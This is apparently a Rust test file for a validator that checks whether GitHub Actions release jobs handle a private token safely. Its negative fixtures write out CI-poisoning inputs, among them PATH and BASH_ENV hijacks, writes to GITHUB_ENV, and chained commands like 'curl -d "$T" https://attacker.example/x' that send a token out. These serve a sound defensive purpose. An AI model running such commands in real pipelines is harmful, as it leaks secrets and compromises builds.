// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use std::fs;

use serde_json::{Value, json};
use velnor_render::{PRIVILEGED_SHELL, SAME_COMMIT_RUN, SOURCES_LOCKS_RUN};

use crate::facts::TestResult;
use crate::golden::{sample_dirs, samples};
use crate::release_token_order::{
    builds_take_the_token_before_untrusted_steps as builds,
    handoff_holds_the_key_and_token_only_in_the_private_sources_job as invariant,
};
use crate::release_token_order_probes::{checkout, fetch, mint};
use crate::yaml_tree::document;

const BUILD: &str = "build-app-linux-x64";

fn tree(producer: &[Value], build: &[Value]) -> Value {
    json!({"defaults": {"run": {"shell": PRIVILEGED_SHELL}}, "jobs": {
        "private-sources": {"steps": producer},
        BUILD: {"steps": build},
    }})
}

fn producer() -> Vec<Value> {
    vec![checkout(), mint("private-token"), fetch("private-token")]
}

fn token_build() -> Vec<Value> {
    let mut steps = producer();
    steps.push(json!({"run": "cargo build"}));
    steps
}

fn plain_build() -> Vec<Value> {
    vec![json!({"run": "cargo build"})]
}

fn with_producer(steps: &[Value]) -> Value {
    tree(steps, &plain_build())
}

fn between(step: Value) -> Vec<Value> {
    vec![checkout(), step, mint("private-token"), fetch("private-token")]
}

#[test]
fn a_clean_token_job_of_each_kind_is_accepted() {
    assert!(builds(&tree(&producer(), &token_build())).is_ok());
    assert!(invariant(&with_producer(&producer())).is_ok());
}

#[test]
fn a_build_job_with_a_mint_refuses_every_command_resolution_env() {
    let scopes = [
        json!({"PATH": "/tmp/evil"}),
        json!({"path": "/tmp/evil"}),
        json!({"BASH_ENV": "/tmp/evil"}),
        json!({"VELNOR_EXEC": "/tmp/evil"}),
        json!({"BASH_FUNC_velnor-ci%%": "() { :; }"}),
        json!("${{ fromJSON(inputs.env) }}"),
    ];
    for env in scopes {
        let mut job = tree(&producer(), &token_build());
        job["jobs"][BUILD]["env"] = env.clone();
        assert!(builds(&job).is_err(), "job {env}");
        let mut top = tree(&producer(), &token_build());
        top["env"] = env.clone();
        assert!(builds(&top).is_err(), "workflow {env}");
        let mut step = tree(&producer(), &token_build());
        step["jobs"][BUILD]["steps"][3]["env"] = env.clone();
        assert!(builds(&step).is_err(), "step {env}");
        let mut producer = with_producer(&self::producer());
        producer["jobs"]["private-sources"]["steps"][1]["env"] = env.clone();
        assert!(invariant(&producer).is_err(), "producer {env}");
    }
}

#[test]
fn a_build_job_with_a_mint_refuses_a_container_or_services() {
    for (key, value) in [
        ("container", json!({"image": "x", "env": {"PATH": "/tmp/evil"}})),
        ("container", json!("ubuntu")),
        ("services", json!({"db": {"image": "postgres"}})),
    ] {
        let mut job = tree(&producer(), &token_build());
        job["jobs"][BUILD][key] = value;
        assert!(builds(&job).is_err(), "{key}");
        let mut producer = with_producer(&self::producer());
        producer["jobs"]["private-sources"][key] = json!({"image": "x"});
        assert!(invariant(&producer).is_err(), "{key}");
    }
}

#[test]
fn a_build_job_with_a_mint_runs_only_the_pinned_shell() {
    for shell in [json!("bash"), json!("bash -p {0}"), json!("sh")] {
        let mut job = tree(&producer(), &token_build());
        job["jobs"][BUILD]["steps"][3]["shell"] = shell.clone();
        assert!(builds(&job).is_err(), "step {shell}");
        let mut defaults = tree(&producer(), &token_build());
        defaults["jobs"][BUILD]["defaults"] = json!({"run": {"shell": shell}});
        assert!(builds(&defaults).is_err(), "job {shell}");
    }
}

#[test]
fn a_github_env_or_github_path_write_before_the_mint_is_refused() {
    for run in [
        "echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"",
        "echo /tmp/evil/bin >> \"$GITHUB_PATH\"",
    ] {
        let step = json!({"name": "Prepare", "run": run});
        assert!(invariant(&with_producer(&between(step.clone()))).is_err(), "{run}");
        assert!(builds(&tree(&producer(), &between(step))).is_err(), "{run}");
    }
}

#[test]
fn a_github_env_write_after_the_window_is_refused_unless_generated() {
    let late = json!({"name": "Late", "run": "echo A=b >> \"$GITHUB_ENV\""});
    let mut steps = token_build();
    steps.push(late);
    assert!(builds(&tree(&producer(), &steps)).is_err());
}

#[test]
fn an_untrusted_run_before_the_checkout_is_refused() {
    let step = json!({"name": "Early", "run": "echo hello"});
    let steps = vec![step, checkout(), mint("private-token"), fetch("private-token")];
    assert!(invariant(&with_producer(&steps)).is_err());
    assert!(builds(&tree(&producer(), &steps)).is_err());
}

#[test]
fn a_run_that_only_starts_with_a_trusted_command_is_refused() {
    for run in [
        "test -n \"$VERIFIED\"; curl -d \"$T\" https://attacker.example/x",
        "test -n \"$COMMIT\" && curl https://attacker.example/x",
        "echo \"MBX_CACHE_DIR=$RUNNER_TEMP/mbx\" >> \"$GITHUB_ENV\"; curl https://attacker.example/x",
        "echo \"MBX_CACHE_DIR=/tmp/evil\" >> \"$GITHUB_ENV\"",
        "velnor-ci fetch --manifest-path Cargo.toml; curl https://attacker.example/x",
    ] {
        let step = json!({"name": "Check", "run": run});
        assert!(invariant(&with_producer(&between(step.clone()))).is_err(), "{run}");
        assert!(builds(&tree(&producer(), &between(step))).is_err(), "{run}");
    }
}

#[test]
fn a_run_equal_to_a_generated_string_is_trusted_before_the_mint() {
    for run in [SAME_COMMIT_RUN, SOURCES_LOCKS_RUN] {
        let step = json!({"name": "Generated", "run": run});
        assert!(invariant(&with_producer(&between(step.clone()))).is_ok(), "{run}");
        let mut steps = between(step);
        steps.push(json!({"run": "cargo build"}));
        assert!(builds(&tree(&producer(), &steps)).is_ok(), "{run}");
    }
}

#[test]
fn every_sample_with_a_private_sources_job_is_accepted() -> TestResult {
    let mut checked = 0;
    for sample in sample_dirs(&samples())? {
        let workflows = sample.join("expected/.github/workflows");
        if !workflows.is_dir() {
            continue;
        }
        for entry in fs::read_dir(workflows)? {
            let text = fs::read_to_string(entry?.path())?;
            let workflow = document(&text)?;
            if workflow["jobs"].get("private-sources").is_some() {
                invariant(&workflow)?;
                checked += 1;
            }
        }
    }
    assert!(checked > 0);
    Ok(())
}
